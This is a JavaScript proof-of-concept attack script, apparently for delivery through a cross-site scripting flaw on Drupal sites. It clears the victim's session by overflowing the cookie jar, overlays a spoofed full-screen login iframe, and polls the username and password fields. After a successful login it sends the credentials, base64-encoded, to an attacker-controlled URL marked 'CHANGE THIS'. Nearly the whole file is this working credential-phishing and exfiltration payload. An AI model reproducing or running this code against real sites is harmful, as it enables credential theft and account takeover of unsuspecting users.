function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  displayLogMsg('DOM ELEMENTS DELETED');
  return;
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  // CLEAR COOKIE JAR - DISCONNECTS VICTIM USER FROM WEB APPLICATION (IF AUTHENTICATED; CLIENT-SIDE ONLY)
  cookieJarOverflow();
  displayLogMsg('DRUPAL SESSION COOKIE NAME (TO MONITOR): ' + drupalSessionCookieName);
  return;
}
function cookieJarOverflow() {
  const cookieJarLimit = 400;        // ADJUST, IF REQUIRED
  const cookieNameBase = 'cookie';   // ADJUST, IF REQUIRED
  let cookiePostfixValid = '=a;';
  const cookiePostfixInvalid = '=a; expires=Thu, 01 Jan 1970 00:00:01 GMT;';
  if (location.protocol == 'https:') {
    cookiePostfixValid += ' Secure;';
  }
  function fillCookieJar(inputCookieJarLimit, inputCookiePostfix) {
    for(let index=0; index<inputCookieJarLimit; index++) {
      document.cookie = cookieNameBase + index + inputCookiePostfix;
    }
  }
  fillCookieJar(cookieJarLimit, cookiePostfixValid);
  fillCookieJar(cookieJarLimit, cookiePostfixInvalid);
  displayLogMsg('COOKIE JAR EMPTIED => GAINED UNAUTHENTICATED CONTEXT');
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // GET LOGIN PAGE TITLE
  getUriTitle(drupalUriPathLogin)
    .then(result => {
      drupalUriLoginTitle = result;
      displayLogMsg('LOGIN PAGE TITLE: ' + drupalUriLoginTitle);
    })
    .then(result => {
      // SET WINDOW ADDRESS BAR TO LOGIN PAGE URI
      window.history.replaceState(null, null, drupalUriLogin);
      displayLogMsg('SET WINDOW ADDRESS BAR TO LOGIN PAGE URI');
      // SET WINDOW TITLE TO LOGIN PAGE TITLE
      window.top.document.title = drupalUriLoginTitle;
      displayLogMsg('SET WINDOW TITLE TO LOGIN PAGE TITLE');
      // LOAD LOGIN PAGE IN FULL SCREEN IFRAME
      addIframeToCurrPage();
    });
}
async function getUriTitle(inputUri) {
  return await fetch(inputUri)
    .then(response => response.text())
    .then(body => new DOMParser().parseFromString(body, 'text/html').title);
}
function addIframeToCurrPage() {
  const ifr = document.createElement('iframe');
  ifr.id = ifrId;
  ifr.setAttribute('src', drupalUriLogin);
  ifr.style.position = 'fixed';
  ifr.style.left = '0px';
  ifr.style.top = '0px';
  ifr.style.width = '100%';
  ifr.style.height = '100%';
  ifr.style.border = '0';
  document.body.appendChild(ifr);
  displayLogMsg('CURRENT PAGE LAID OVER WITH LOGIN PAGE VIA IFRAME');
  // ADD EVENTLISTENER
  //   TRIGGER ONCE IFRAME FULLY LOADED
  ifr.addEventListener('load', () => {
    // [CASE] IFRAME DOCUMENT EXISTS
    if (ifr.contentDocument) {
      const iframeCurrentUri = ifr.contentWindow.location.href;
      // SET PARENT WINDOW ADDRESS BAR TO CURRENT URI OF IFRAME
      window.history.replaceState(null, null, iframeCurrentUri);
      displayLogMsg('PARENT WINDOW - CONTENT UPDATE - URI: ' + iframeCurrentUri);
      // SET PARENT WINDOW TITLE TO CURRENT TITLE OF IFRAME
      getUriTitle(iframeCurrentUri)
        .then(result => {
          window.top.document.title = result;
          displayLogMsg('PARENT WINDOW - CONTENT UPDATE - TITLE: ' + result);
        });
      // [CASE] INTERVAL MONITOR EXISTS
      if (intervalMonitor) {
        // STOP INTERVAL FROM REPEATING
        clearInterval(intervalMonitor);
        intervalMonitor = null;
        displayLogMsg('MONITORING USER ACTIVITY - STOP (UNAUTHENTICATED/AUTHENTICATED)');
      }
      // [CASE] USER IS NOT LOGGED IN
      if (!isUserLoggedIn) {
        // [CASE] POST-AUTHENTICATION HTTPONLY SESSION COOKIE CREATED (I.E. USER JUST SUCCESSFULLY LOGGED IN)
        if (doesHttpOnlyCookieExist(drupalSessionCookieName)) {
          // SET USER STATUS TO LOGGED IN
          isUserLoggedIn = true;
          displayLogMsg('USER SUCCESSFULLY LOGGED IN');
          // EXFILTRATE CREDENTIALS
          exfilCreds();
        }
        // [CASE] CURRENT URI OF IFRAME IS LOGIN PAGE
        if (iframeCurrentUri.split('?')[0] == drupalUriLogin) {
          displayLogMsg('USER IS NOT LOGGED IN AND CURRENT URI OF IFRAME IS LOGIN PAGE');
          // KEEP MONITORING USER LOGIN INPUT ACTIVITY
          displayLogMsg('MONITOR USER ACTIVITY - START (UNAUTHENTICATED)');
          intervalMonitor = setInterval(() => {
            // GET HTML CONTENT OF IFRAME
            let ifrHtml = ifr.contentDocument;
            // [CASE] HTML OF IFRAME EXISTS (I.E. PAGE SUCCESSFULLY LOADED IN WEB BROWSER WITHIN IFRAME)
            if (ifrHtml) {
              getLoginCreds(ifrHtml);
            }
          }, 100);
        }
      }
      // [CASE] USER IS LOGGED IN
      else {
        displayLogMsg('USER IS LOGGED IN');
        // KEEP MONITORING USER LOGOUT ACTIVITY
        displayLogMsg('MONITOR USER ACTIVITY - START (AUTHENTICATED)');
        intervalMonitor = setInterval(() => {
          // [CASE] USER IS LOGGED IN AND POST-AUTHENTICATION HTTPONLY SESSION COOKIE DELETED/DOES NOT EXIST (I.E. USER JUST SUCCESSFULLY LOGGED OUT)
          if ((isUserLoggedIn) && (!doesHttpOnlyCookieExist(drupalSessionCookieName))) {
            // SET USER STATUS TO LOGGED OUT
            isUserLoggedIn = false;
            displayLogMsg('USER SUCCESSFULLY LOGGED OUT');
          }
        }, 100);
      }
    }
  });
}
function doesHttpOnlyCookieExist(inputCookieName) {
  var currentDateTime = new Date();
  // COOKIE VALID FOR ONE MINUTE
  currentDateTime.setTime((currentDateTime.getTime() + 60000));
  const cookieExpiry = 'expires=' + currentDateTime.toUTCString();
  document.cookie = inputCookieName + '=test123; path=/;' + cookieExpiry;
  const cookieExists = (document.cookie.indexOf(inputCookieName + '=') == -1);
  // [CASE] COOKIE DOES NOT EXIST => COOKIE WAS CREATED => REMOVE CREATED COOKIE
  if (!cookieExists) {
    document.cookie = inputCookieName + '=test123; path=/; expires=Thu, 01 Jan 1970 00:00:01 GMT;';
  }
  return cookieExists;
}
async function getLoginCreds(inputIfrHtml) {
  // [CASE] HTML ELEMENTS WITH USERNAME AND PASSWORD FIELDS EXIST IN IFRAME
  if ((inputIfrHtml.getElementById(usernameElementId)) && (inputIfrHtml.getElementById(passwordElementId))) {
    // GET STOLEN USERNAME
    stolenUsername = inputIfrHtml.getElementById(usernameElementId).value;
    // GET STOLEN PASSWORD
    stolenPassword = inputIfrHtml.getElementById(passwordElementId).value;
  }
  return;
}
async function exfilCreds() {
  displayLogMsg('EXFILTRATING CREDENTIALS: ' + stolenUsername + ':' + stolenPassword);
  await getUri(attVpsExfilCreds + '?user=' + encodeURIComponent(btoa(stolenUsername)) + '&pass=' + encodeURIComponent(btoa(stolenPassword)));
}
async function getUri(inputUri) {
  return await fetch(inputUri, { cache: 'no-store' }, { mode: 'no-cors' });
}
function SHA256(s) {
  var chrsz = 8;
  var hexcase = 0;
  function safe_add (x, y) {
    var lsw = (x & 0xFFFF) + (y & 0xFFFF);
    var msw = (x >> 16) + (y >> 16) + (lsw >> 16);
    return (msw << 16) | (lsw & 0xFFFF);
  }
  function S (X, n) { return ( X >>> n ) | (X << (32 - n)); }
  function R (X, n) { return ( X >>> n ); }
  function Ch(x, y, z) { return ((x & y) ^ ((~x) & z)); }
  function Maj(x, y, z) { return ((x & y) ^ (x & z) ^ (y & z)); }
  function Sigma0256(x) { return (S(x, 2) ^ S(x, 13) ^ S(x, 22)); }
  function Sigma1256(x) { return (S(x, 6) ^ S(x, 11) ^ S(x, 25)); }
  function Gamma0256(x) { return (S(x, 7) ^ S(x, 18) ^ R(x, 3)); }
  function Gamma1256(x) { return (S(x, 17) ^ S(x, 19) ^ R(x, 10)); }
  function core_sha256 (m, l) {
    var K = new Array(0x428A2F98, 0x71374491, 0xB5C0FBCF, 0xE9B5DBA5, 0x3956C25B, 0x59F111F1, 0x923F82A4, 0xAB1C5ED5, 0xD807AA98, 0x12835B01, 0x243185BE, 0x550C7DC3, 0x72BE5D74, 0x80DEB1FE, 0x9BDC06A7, 0xC19BF174, 0xE49B69C1, 0xEFBE4786, 0xFC19DC6, 0x240CA1CC, 0x2DE92C6F, 0x4A7484AA, 0x5CB0A9DC, 0x76F988DA, 0x983E5152, 0xA831C66D, 0xB00327C8, 0xBF597FC7, 0xC6E00BF3, 0xD5A79147, 0x6CA6351, 0x14292967, 0x27B70A85, 0x2E1B2138, 0x4D2C6DFC, 0x53380D13, 0x650A7354, 0x766A0ABB, 0x81C2C92E, 0x92722C85, 0xA2BFE8A1, 0xA81A664B, 0xC24B8B70, 0xC76C51A3, 0xD192E819, 0xD6990624, 0xF40E3585, 0x106AA070, 0x19A4C116, 0x1E376C08, 0x2748774C, 0x34B0BCB5, 0x391C0CB3, 0x4ED8AA4A, 0x5B9CCA4F, 0x682E6FF3, 0x748F82EE, 0x78A5636F, 0x84C87814, 0x8CC70208, 0x90BEFFFA, 0xA4506CEB, 0xBEF9A3F7, 0xC67178F2);
    var HASH = new Array(0x6A09E667, 0xBB67AE85, 0x3C6EF372, 0xA54FF53A, 0x510E527F, 0x9B05688C, 0x1F83D9AB, 0x5BE0CD19);
    var W = new Array(64);
    var a, b, c, d, e, f, g, h, i, j;
    var T1, T2;
    m[l >> 5] |= 0x80 << (24 - l % 32);
    m[((l + 64 >> 9) << 4) + 15] = l;
    for ( var i = 0; i<m.length; i+=16 ) {
      a = HASH[0];
      b = HASH[1];
      c = HASH[2];
      d = HASH[3];
      e = HASH[4];
      f = HASH[5];
      g = HASH[6];
      h = HASH[7];
      for ( var j = 0; j<64; j++) {
        if (j < 16) W[j] = m[j + i];
        else W[j] = safe_add(safe_add(safe_add(Gamma1256(W[j - 2]), W[j - 7]), Gamma0256(W[j - 15])), W[j - 16]);
        T1 = safe_add(safe_add(safe_add(safe_add(h, Sigma1256(e)), Ch(e, f, g)), K[j]), W[j]);
        T2 = safe_add(Sigma0256(a), Maj(a, b, c));
        h = g;
        g = f;
        f = e;
        e = safe_add(d, T1);
        d = c;
        c = b;
        b = a;
        a = safe_add(T1, T2);
      }
      HASH[0] = safe_add(a, HASH[0]);
      HASH[1] = safe_add(b, HASH[1]);
      HASH[2] = safe_add(c, HASH[2]);
      HASH[3] = safe_add(d, HASH[3]);
      HASH[4] = safe_add(e, HASH[4]);
      HASH[5] = safe_add(f, HASH[5]);
      HASH[6] = safe_add(g, HASH[6]);
      HASH[7] = safe_add(h, HASH[7]);
    }
    return HASH;
  }
  function str2binb (str) {
    var bin = Array();
    var mask = (1 << chrsz) - 1;
    for(var i = 0; i < str.length * chrsz; i += chrsz) {
      bin[i>>5] |= (str.charCodeAt(i / chrsz) & mask) << (24 - i % 32);
    }
    return bin;
  }
  function Utf8Encode(string) {
    string = string.replace(/\r\n/g,'\n');
    var utftext = '';
    for (var n = 0; n < string.length; n++) {
      var c = string.charCodeAt(n);
      if (c < 128) {
        utftext += String.fromCharCode(c);
      }
      else if((c > 127) && (c < 2048)) {
        utftext += String.fromCharCode((c >> 6) | 192);
        utftext += String.fromCharCode((c & 63) | 128);
      }
      else {
        utftext += String.fromCharCode((c >> 12) | 224);
        utftext += String.fromCharCode(((c >> 6) & 63) | 128);
        utftext += String.fromCharCode((c & 63) | 128);
      }
    }
    return utftext;
  }
  function binb2hex (binarray) {
    var hex_tab = hexcase ? '0123456789ABCDEF' : '0123456789abcdef';
    var str = '';
    for(var i = 0; i < binarray.length * 4; i++) {
      str += hex_tab.charAt((binarray[i>>2] >> ((3 - i % 4)*8+4)) & 0xF) + hex_tab.charAt((binarray[i>>2] >> ((3 - i % 4)*8 )) & 0xF);
    }
    return str;
  }
  s = Utf8Encode(s);
  return binb2hex(core_sha256(str2binb(s), s.length * chrsz));
}
// HARDCODED VALUES
const attVpsExfilCreds = 'http://192.168.8.24/exfil';   // !!! CHANGE THIS !!!
const drupalUriPathWebRoot = '/';                       // !!! CHANGE THIS !!!
const drupalUriPathLogin = drupalUriPathWebRoot + 'user/login';
const drupalUriLogin = window.location.protocol + '//' + window.location.hostname + drupalUriPathLogin;
//   https://www.drupal.org/forum/support/post-installation/2006-08-25/drupal-session-cookies#comment-7079954
//     https://github.com/PharOutLabs/SHA256-JS
const drupalSessionCookieName = 'SESS' + SHA256(window.location.hostname).slice(0, 32);
let drupalUriLoginTitle = '';
const ifrId = 'loginifr';
let usernameElementId = 'edit-name';
let passwordElementId = 'edit-pass';
let stolenUsername = '';
let stolenPassword = '';
let isUserLoggedIn = false;
let intervalMonitor = null;
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
